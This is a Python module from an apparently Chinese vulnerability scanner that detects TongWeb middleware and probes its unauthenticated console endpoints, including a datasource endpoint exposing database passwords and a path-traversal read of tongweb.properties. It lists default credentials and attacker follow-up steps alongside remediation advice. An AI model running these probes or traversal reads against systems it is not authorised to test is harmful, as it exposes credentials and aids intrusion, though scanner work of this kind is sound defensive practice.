"""东方通 TongWeb 检测 POC

东方通 TongWeb 是国产 Java 应用服务器中间件，广泛用于替代 WebLogic/WebSphere，
在政府/国企信息化系统中大量部署。
检测：控制台未授权访问 + 敏感端点暴露 + 已知漏洞路径。
"""

import asyncio
from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_CRITICAL, SEVERITY_HIGH


class TongWebPOC(BasePOC):
    tags = ["tongweb", "tonglink", "java", "middleware", "china", "rce"]
    name = "东方通 TongWeb 未授权/RCE"
    severity = SEVERITY_CRITICAL
    category = "代码执行漏洞"

    PORTS = [8088, 8080, 9060, 9061, 80, 443, 8443, 7001]

    FINGERPRINT_PATHS = [
        ("/console/", ["TongWeb", "tongweb", "console"]),
        ("/tongweb/", ["TongWeb", "tongweb"]),
        ("/dms/", ["TongWeb", "tongweb", "dms"]),
    ]

    SENSITIVE_PATHS = [
        # 控制台入口
        ("/console/rest/applications", ["application", "contextRoot", "deploymentState"], "应用列表"),
        ("/console/rest/jvm", ["memory", "threading", "gc"], "JVM 监控信息"),
        ("/console/rest/threadDump", ["thread", "stack", "state"], "线程 Dump"),
        # 敏感配置
        ("/console/rest/datasources", ["datasource", "jdbc", "pool"], "数据源配置 (含数据库密码)"),
        ("/tongweb/status", ["server", "status", "running"], "服务器状态"),
        # WebLogic 兼容路径 (TongWeb 也支持)
        ("/console/login/LoginForm.jsp", ["login", "password", "TongWeb"], "控制台登录页"),
        # 文件读取漏洞探测
        ("/console/rest/logs?filePath=../conf/tongweb.properties", ["tongweb", "server", "port"], "配置文件读取"),
    ]

    TW_INDICATORS = [
        "TongWeb", "tongweb", "TongWeb Server",
        "TongTech", "东方通", "tongtech",
        "tongweb-console",
    ]

    async def check(self) -> Optional[bool]:
        host = self.target.host

        async def _probe_port(port: int) -> Optional[list]:
            scheme = "https" if port in (443, 8443) else "http"
            base = f"{scheme}://{host}:{port}"
            found = []

            # 指纹确认
            is_tongweb = False
            for fpath, keywords in self.FINGERPRINT_PATHS:
                try:
                    resp = await self.http.get(f"{base}{fpath}", use_cache=False)
                except Exception:
                    continue
                if not resp:
                    continue
                text = resp.get("text", "")
                status = resp.get("status", 0)
                if status in (200, 302, 401) and any(
                    kw.lower() in text.lower() for kw in keywords
                ):
                    is_tongweb = True
                    found.append({"url": f"{base}{fpath}", "desc": "TongWeb 指纹确认",
                                  "snippet": text[:200]})
                    break
                # 也检查 header
                server_hdr = resp.get("headers", {}).get("Server", "")
                if "TongWeb" in server_hdr or "tongweb" in server_hdr.lower():
                    is_tongweb = True
                    found.append({"url": f"{base}{fpath}", "desc": f"TongWeb 指纹 (Server: {server_hdr})",
                                  "snippet": server_hdr})
                    break

            if not is_tongweb:
                return None

            # 探测敏感端点
            for path, keywords, desc in self.SENSITIVE_PATHS:
                try:
                    resp = await self.http.get(f"{base}{path}", use_cache=False)
                except Exception:
                    continue
                if not resp:
                    continue
                text = resp.get("text", "")
                status = resp.get("status", 0)
                if status == 200 and any(kw.lower() in text.lower() for kw in keywords):
                    found.append({"url": f"{base}{path}", "desc": desc,
                                  "snippet": text[:300].replace("\n", " ")})
            return found

        results = await asyncio.gather(*[_probe_port(p) for p in self.PORTS])
        all_findings = []
        for f in results:
            if f:
                all_findings.extend(f)

        if not all_findings:
            return None

        hit_count = len(all_findings)
        config_hit = any("datasource" in f["url"] or "properties" in f["url"] for f in all_findings)

        detail_lines = [
            f"发现东方通 TongWeb 中间件，命中 {hit_count} 个端点："
        ]
        for f in all_findings:
            detail_lines.append(f"  - {f['url']} → {f['desc']}")

        if config_hit:
            detail_lines.append(
                "\n可读取数据库配置/服务器配置！"
                "东方通 TongWeb 控制台如未授权，攻击者可：\n"
                "  1. 读取数据源配置（数据库连接信息/密码）\n"
                "  2. 部署恶意 WAR/EAR 应用实现 RCE\n"
                "  3. 读取服务器配置文件、日志等敏感信息\n"
                "  4. 通过 JNDI 注入等方式进一步渗透"
            )

        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=self.name,
            severity=SEVERITY_CRITICAL if config_hit else SEVERITY_HIGH,
            target=f"{host}:{all_findings[0]['url'].split('://')[1].split('/')[0] if all_findings else host}",
            detail="\n".join(detail_lines),
            evidence=all_findings[0]["snippet"] if all_findings else "",
            solution=(
                "1. 启用 TongWeb 控制台认证（console.realm）\n"
                "2. 修改默认控制台端口 8088 为非标准端口\n"
                "3. 防火墙限制控制台端口仅运维IP访问\n"
                "4. 升级 TongWeb 到最新版本，安装官方安全补丁\n"
                "5. 禁用不必要的 REST API 端点\n"
                "6. 更换默认的 admin/admin 或 tongtech/tongtech 密码"
            ),
        ))
        return True
